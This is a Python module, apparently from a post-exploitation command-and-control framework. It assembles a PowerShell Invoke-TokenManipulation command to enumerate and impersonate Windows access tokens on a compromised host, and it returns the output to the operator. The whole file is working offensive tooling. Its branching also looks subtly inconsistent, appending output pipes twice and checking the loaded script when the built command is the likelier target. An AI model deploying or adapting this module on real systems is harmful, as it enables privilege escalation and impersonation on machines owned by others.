from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.option_util import coerce_legacy_value


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script_end = "Invoke-TokenManipulation"

        outputf = params.get("OutputFunction", "Out-String")

        if params["RevToSelf"]:
            script_end += " -RevToSelf"
        if params["WhoAmI"]:
            script_end += " -WhoAmI"
        if params["ShowAll"]:
            script_end += " -ShowAll"
            script_end += (
                f" | {outputf} | "
                + '%{$_ + "`n"};"`n'
                + str(context.module.name.split("/")[-1])
                + ' completed!"'
            )

        for option, raw_value in params.items():
            values = coerce_legacy_value(raw_value)
            if (
                option.lower()
                not in ["agent", "outputfunction", "revtoself", "whoami", "showall"]
                and values
                and values.lower() != "false"
            ):
                if values.lower() == "true":
                    script_end += " -" + str(option)
                else:
                    script_end += " -" + str(option) + " " + str(values)

        # Plain source text; the old code tested whatever get_module_source returned.
        script = context.load_script()
        if script.endswith("Invoke-TokenManipulation") or script.endswith("-ShowAll"):
            script_end += "| Select-Object Domain, Username, ProcessId, IsElevated, TokenType | ft -autosize"
            script_end += (
                f" | {outputf} | "
                + '%{$_ + "`n"};"`n'
                + str(context.module.name.split("/")[-1])
                + ' completed!"'
            )
        else:
            script_end += (
                f" | {outputf} | "
                + '%{$_ + "`n"};"`n'
                + str(context.module.name.split("/")[-1])
                + ' completed!"'
            )
            if not params["RevToSelf"]:
                script_end += ';"`nUse credentials/tokens with RevToSelf option to revert token privileges"'

        return context.finish(script_end)
